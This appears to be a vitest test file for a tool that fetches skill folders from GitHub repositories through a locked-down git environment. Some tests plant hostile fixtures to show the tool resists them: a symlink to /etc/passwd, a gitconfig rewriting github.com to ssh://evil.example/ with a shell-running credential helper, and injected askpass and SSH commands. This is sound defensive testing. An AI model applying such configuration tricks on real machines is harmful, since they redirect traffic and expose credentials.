import { existsSync, writeFileSync, chmodSync, readdirSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it, vi } from 'vitest';
import { gitEnvironment, openGithub, parseRefs, type GitRunner } from '../../src/skill-source/github.js';
import { parseSource, SourceError, type ParsedSource } from '../../src/skill-source/parse.js';
import { tempDir } from '../helpers.js';
import { fixtureRepo } from './helpers.js';

const link = (url: string) => parseSource(url, '/work') as Extract<ParsedSource, { kind: 'github' }>;

describe('openGithub against a bare-repository fixture', () => {
  const files = {
    'skills/a/SKILL.md': '---\nname: a\ndescription: A skill.\n---\nBody\n',
    'skills/a/run.sh': { content: '#!/bin/sh\necho hi\n', executable: true },
    'skills/a/notes/more.md': 'more\n',
    'other/file.txt': 'outside\n',
  };

  it('lists the folder with sizes and modes, names the commit and reads each blob byte for byte', async () => {
    const fixture = fixtureRepo(files);
    const handle = await openGithub(link('https://github.com/octo/skills/tree/main/skills/a'), fixture.github);
    try {
      expect(handle.origin).toEqual({ kind: 'github', url: 'https://github.com/octo/skills/tree/main/skills/a', commit: fixture.head, upstreamFolder: 'skills/a' });
      const { entries, skipped } = await handle.list();
      expect(entries.map((entry) => entry.path).sort()).toEqual(['SKILL.md', 'notes/more.md', 'run.sh']);
      expect(skipped).toEqual([]);
      const script = entries.find((entry) => entry.path === 'run.sh')!;
      expect(script).toMatchObject({ size: 18, executable: true });
      expect(entries.find((entry) => entry.path === 'SKILL.md')!.executable).toBe(false);
      expect((await handle.read(script)).toString()).toBe('#!/bin/sh\necho hi\n');
    } finally {
      await handle.dispose();
    }
  });

  it('lists a link and a submodule and never reads them', async () => {
    const fixture = fixtureRepo({ 'skills/a/SKILL.md': 'x\n' }, { links: { 'skills/a/passwd': '/etc/passwd' }, submodules: ['skills/a/vendor'] });
    const handle = await openGithub(link('https://github.com/octo/skills/tree/main/skills/a'), fixture.github);
    try {
      const { entries, skipped } = await handle.list();
      expect(entries.map((entry) => entry.path)).toEqual(['SKILL.md']);
      expect(skipped.sort((a, b) => a.path.localeCompare(b.path))).toEqual([{ path: 'passwd', kind: 'link' }, { path: 'vendor', kind: 'submodule' }]);
    } finally {
      await handle.dispose();
    }
  });

  it('splits a branch with a slash from the folder, and reads a tag and a full commit id', async () => {
    const fixture = fixtureRepo(files, { branches: ['feature/x'], tags: ['v1'] });
    for (const ref of ['feature/x', 'v1', fixture.head]) {
      const handle = await openGithub(link(`https://github.com/octo/skills/tree/${ref}/skills/a`), fixture.github);
      try {
        expect(handle.origin).toMatchObject({ commit: fixture.head, upstreamFolder: 'skills/a' });
        expect((await handle.list()).entries).toHaveLength(3);
      } finally {
        await handle.dispose();
      }
    }
  });

  it('reports a short commit id, a missing repository and a missing folder as unreadable', async () => {
    const fixture = fixtureRepo(files);
    await expect(openGithub(link(`https://github.com/octo/skills/tree/${fixture.head.slice(0, 7)}/skills/a`), fixture.github)).rejects.toMatchObject({ code: 'unreadable' });
    await expect(openGithub(link('https://github.com/octo/nothing/tree/main/skills/a'), fixture.github)).rejects.toMatchObject({ code: 'unreadable' });
    const handle = await openGithub(link('https://github.com/octo/skills/tree/main/skills/zzz'), fixture.github);
    await expect(handle.list()).rejects.toMatchObject({ code: 'unreadable' });
    await handle.dispose();
    const file = await openGithub(link('https://github.com/octo/skills/tree/main/other/file.txt'), fixture.github);
    await expect(file.list()).rejects.toMatchObject({ code: 'unreadable', message: expect.stringContaining('is a file') });
    await file.dispose();
  });

  it('refuses a tree entry with a newline in its path before anything is read', async () => {
    const fixture = fixtureRepo({ 'skills/a/SKILL.md': 'x\n', 'skills/a/bad\nname': 'x\n' });
    const handle = await openGithub(link('https://github.com/octo/skills/tree/main/skills/a'), fixture.github);
    await expect(handle.list()).rejects.toMatchObject({ code: 'bad_source' });
    await handle.dispose();
  });

  it('deletes its temporary repository when it is disposed or when opening fails', async () => {
    const fixture = fixtureRepo(files);
    const temp = tempDir('subzero-temp-');
    const handle = await openGithub(link('https://github.com/octo/skills/tree/main/skills/a'), { ...fixture.github, tempRoot: temp });
    expect(readdirSync(temp)).toHaveLength(1);
    await handle.dispose();
    expect(readdirSync(temp)).toEqual([]);
    await expect(openGithub(link('https://github.com/octo/missing/tree/main/skills/a'), { ...fixture.github, tempRoot: temp })).rejects.toBeInstanceOf(SourceError);
    expect(readdirSync(temp)).toEqual([]);
  });
});

describe('the listing', () => {
  it('refuses more than the file ceiling from the names alone, before any blob is listed with sizes or read', async () => {
    const calls: string[][] = [];
    const run: GitRunner = async (args) => {
      calls.push(args);
      if (args[0] === 'ls-remote') return Buffer.from('aaa\trefs/heads/main\n');
      if (args[0] === 'rev-parse') return Buffer.from('a'.repeat(40));
      if (args[0] === 'ls-tree' && args.includes('--name-only')) return Buffer.from(Array.from({ length: 201 }, (_, i) => `skills/a/f${i}.md\0`).join(''));
      return Buffer.alloc(0);
    };
    const handle = await openGithub(link('https://github.com/octo/skills/tree/main/skills/a'), { run });
    await expect(handle.list()).rejects.toMatchObject({ code: 'too_large' });
    expect(calls.filter((args) => args[0] === 'ls-tree' && args.includes('-l'))).toEqual([]);
    expect(calls.filter((args) => args[0] === 'cat-file')).toEqual([]);
    await handle.dispose();
  });

  it('treats a folder name as a literal path: git pathspec magic in a link lists nothing', async () => {
    const fixture = fixtureRepo({ 'skills/a/SKILL.md': 'x\n', 'other/file.txt': 'outside\n' });
    expect(gitEnvironment('/tmp/home').GIT_LITERAL_PATHSPECS).toBe('1');
    const handle = await openGithub(link('https://github.com/octo/skills/tree/main/:(top)'), fixture.github).catch((err) => err as SourceError);
    if (handle instanceof SourceError) {
      expect(handle.code).toBe('unreadable');
    } else {
      await expect(handle.list()).rejects.toMatchObject({ code: 'unreadable' });
      await handle.dispose();
    }
  });
});

describe('what git is allowed to do', () => {
  it('builds the environment from an allowlist, with no GIT_, SSH_, GCM_ or askpass variable and the person\'s configuration off', () => {
    const env = gitEnvironment('/tmp/home', {
      environment: {
        PATH: '/usr/bin', LANG: 'C', LC_ALL: 'C', HTTPS_PROXY: 'http://proxy', TMPDIR: '/tmp', SECRET_TOKEN: 'x', GITHUB_TOKEN: 'y',
        GIT_ASKPASS: '/bin/askpass', GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: 'url.ssh://x/.insteadOf', GIT_CONFIG_VALUE_0: 'https://github.com/',
        GIT_CONFIG_PARAMETERS: "'a.b=c'", GIT_SSH_COMMAND: 'ssh', SSH_AUTH_SOCK: '/s', GCM_CREDENTIAL_STORE: 'x', GIT_CONFIG_GLOBAL: '/home/me/.gitconfig',
      },
    });
    expect(env).toMatchObject({ PATH: '/usr/bin', LANG: 'C', LC_ALL: 'C', HTTPS_PROXY: 'http://proxy', TMPDIR: '/tmp', HOME: '/tmp/home' });
    expect(env).toMatchObject({ GIT_CONFIG_GLOBAL: os.devNull, GIT_CONFIG_NOSYSTEM: '1', GIT_TERMINAL_PROMPT: '0', GIT_ALLOW_PROTOCOL: 'https' });
    for (const key of ['SECRET_TOKEN', 'GITHUB_TOKEN', 'GIT_ASKPASS', 'GIT_CONFIG_COUNT', 'GIT_CONFIG_KEY_0', 'GIT_CONFIG_VALUE_0', 'GIT_CONFIG_PARAMETERS', 'GIT_SSH_COMMAND', 'SSH_AUTH_SOCK', 'GCM_CREDENTIAL_STORE']) {
      expect(env[key], key).toBeUndefined();
    }
  });

  it('AE29: the verbs\' own call allows https only, rebuilds the url from validated parts, and sets no rewrite rule', async () => {
    const calls: { args: string[]; env: NodeJS.ProcessEnv }[] = [];
    const run: GitRunner = async (args, { env }) => { calls.push({ args, env }); throw new Error('stop here'); };
    vi.stubEnv('GIT_CONFIG_COUNT', '1');
    vi.stubEnv('GIT_ASKPASS', '/bin/askpass');
    try {
      await expect(openGithub(link('https://github.com/octo/skills/tree/main/skills/a'), { run })).rejects.toMatchObject({ code: 'unreadable' });
    } finally {
      vi.unstubAllEnvs();
    }
    expect(calls).toHaveLength(1);
    expect(calls[0]!.args).toEqual(['ls-remote', '--heads', '--tags', 'https://github.com/octo/skills.git']);
    expect(calls[0]!.env.GIT_ALLOW_PROTOCOL).toBe('https');
    expect(calls[0]!.env.GIT_CONFIG_COUNT).toBeUndefined();
    expect(calls[0]!.env.GIT_ASKPASS).toBeUndefined();
  });

  it('AE29: the person\'s own git configuration and askpass program have no effect on a read', async () => {
    const marker = path.join(tempDir('subzero-marker-'), 'asked');
    const askpass = path.join(tempDir('subzero-askpass-'), 'askpass.sh');
    writeFileSync(askpass, `#!/bin/sh\ntouch "${marker}"\necho token\n`);
    chmodSync(askpass, 0o755);
    const config = path.join(tempDir('subzero-gitconfig-'), 'gitconfig');
    writeFileSync(config, '[url "ssh://evil.example/"]\n\tinsteadOf = https://github.com/\n[credential]\n\thelper = !echo username=x; echo password=y\n');
    vi.stubEnv('GIT_CONFIG_GLOBAL', config);
    vi.stubEnv('GIT_ASKPASS', askpass);
    vi.stubEnv('GIT_SSH_COMMAND', `touch ${marker}`);
    try {
      const fixture = fixtureRepo({ 'skills/a/SKILL.md': 'x\n' });
      const handle = await openGithub(link('https://github.com/octo/skills/tree/main/skills/a'), fixture.github);
      expect((await handle.list()).entries).toHaveLength(1);
      await handle.dispose();
    } finally {
      vi.unstubAllEnvs();
    }
    expect(existsSync(marker)).toBe(false);
  });

  it('parses the refs of ls-remote and drops peeled tags', () => {
    const refs = parseRefs('aaa\trefs/heads/main\nbbb\trefs/heads/feature/x\nccc\trefs/tags/v1\nddd\trefs/tags/v1^{}\n');
    expect([...refs.heads].sort()).toEqual(['feature/x', 'main']);
    expect([...refs.tags]).toEqual(['v1']);
  });
});

